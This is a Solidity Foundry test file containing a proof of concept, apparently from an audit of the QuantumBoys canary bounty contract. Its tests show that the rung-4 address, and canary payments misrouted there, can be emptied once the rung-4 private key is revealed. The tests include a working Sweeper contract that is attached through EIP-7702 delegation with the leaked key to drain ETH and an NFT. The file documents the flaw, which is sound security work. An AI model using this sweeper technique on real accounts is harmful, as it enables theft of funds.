// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {QuantumBoys} from "../../src/QuantumBoys.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";

/// Code a key holder can attach to an EOA with EIP-7702 to empty it in one call.
contract Sweeper {
    function sweep(IERC721 nft, uint256 id, address payable to) external {
        if (address(nft) != address(0)) nft.transferFrom(address(this), to, id);
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "send failed");
    }
}

/// PoC: rung4-address-sweepable
///
/// `rung4Address` is the Ethereum account whose private key IS rung 4's key. The canary never
/// holds anything there: rung 4's bounty lives inside the canary contract. reveal() publishes
/// the key (in calldata, in RungFell and in rungInfo(4).key), so from the first rung-4 reveal
/// anyone can sign for that account. Commit-reveal protects only the canary's internal bounty,
/// not ETH or Boys that someone sent to rung4Address.
///
/// In these tests the rung-4 point comes from a test vector, so its key is known up front; in
/// production the point is NUMS and the reveal is the moment the key becomes public.
///
/// These tests PASS while the problem exists (they assert the bad outcome).
contract Rung4AddressSweepable is Base {
    address payable bot = payable(makeAddr("mev bot"));
    address donor = makeAddr("donor");

    /// 1) A donor sends 3 ETH and a holder sends Boy #1 to rung4Address.
    /// 2) Rung 4 falls (commit + reveal by the real breaker).
    /// 3) A bot reads the published key, signs an EIP-7702 delegation with it, and empties the
    ///    account. The canary's rung-4 bounty never included the donation, and the breaker gets
    ///    nothing from it.
    function test_poc_rung4Address_becomesPublicKeyAccount() public {
        address r4 = canary.rung4Address();

        // The "tribute": Boy #1 and 3 ETH sent to the rung-4 address.
        _mint(alice, 1);
        vm.prank(alice);
        boys.transferFrom(alice, r4, 1);
        vm.deal(donor, 3 ether);
        vm.prank(donor);
        (bool sent,) = r4.call{value: 3 ether}("");
        assertTrue(sent, "plain ETH transfer to the rung-4 address succeeds");

        uint256 canaryBalanceBefore = address(canary).balance;
        uint256 rung4BountyBefore = canary.rungInfo(4).bounty;
        assertEq(boys.ownerOf(1), r4);
        assertEq(r4.balance, 3 ether);

        // Rung 4 falls. reveal() writes the key into calldata, the RungFell event and storage.
        _breakRung(4);
        assertTrue(canary.isFallen(4));
        uint256 published = canary.rungInfo(4).key;
        assertEq(vm.addr(published), r4, "the published key signs for rung4Address");

        // The donation never reached the canary: rung 4's bounty is unchanged.
        assertEq(address(canary).balance, canaryBalanceBefore);
        assertEq(canary.rungInfo(4).bounty, rung4BountyBefore);

        // Any bot: sign an EIP-7702 delegation with the published key, then sweep.
        Sweeper impl = new Sweeper();
        vm.signAndAttachDelegation(address(impl), published);
        assertGt(r4.code.length, 0, "code attached to rung4Address via EIP-7702");
        vm.prank(bot);
        Sweeper(r4).sweep(IERC721(address(boys)), 1, bot);

        assertEq(boys.ownerOf(1), bot, "Boy #1 swept by the bot");
        assertEq(bot.balance, 3 ether, "donation swept by the bot");
        assertEq(r4.balance, 0);
        assertEq(makeAddr("quantum attacker").balance, 0, "the breaker got none of it");
    }

    /// The deploy log prints "rung 4 address: <addr>" and then "give this address to the Boy
    /// contract". If the deployer passes rung4Address as the Boy contract's canary, the
    /// constructor accepts it, mint() works and withdraw() pays every canary slice to that EOA,
    /// which anyone can empty once rung 4 is revealed. (The real canary gets nothing.)
    function test_poc_deployLogMixup_canarySliceSweptAfterReveal() public {
        address r4 = canary.rung4Address();
        QuantumBoys wrong = new QuantumBoys(factory, r4, renderer, treasury, mintStart);

        vm.warp(mintStart);
        vm.prank(alice);
        wrong.mint{value: wrong.PRICE() * 10}(alice, 10);
        wrong.withdraw();

        uint256 slice = wrong.CANARY_CUT() * 10;
        assertEq(r4.balance, slice, "canary slice paid to the rung-4 EOA");
        assertEq(wrong.canaryOwed(), 0);
        assertEq(address(canary).balance, 0, "the real canary got nothing");

        _breakRung(4);
        uint256 published = canary.rungInfo(4).key;
        Sweeper impl = new Sweeper();
        vm.signAndAttachDelegation(address(impl), published);
        vm.prank(bot);
        Sweeper(r4).sweep(IERC721(address(0)), 0, bot);
        assertEq(bot.balance, slice, "canary slice swept by the bot");
    }
}
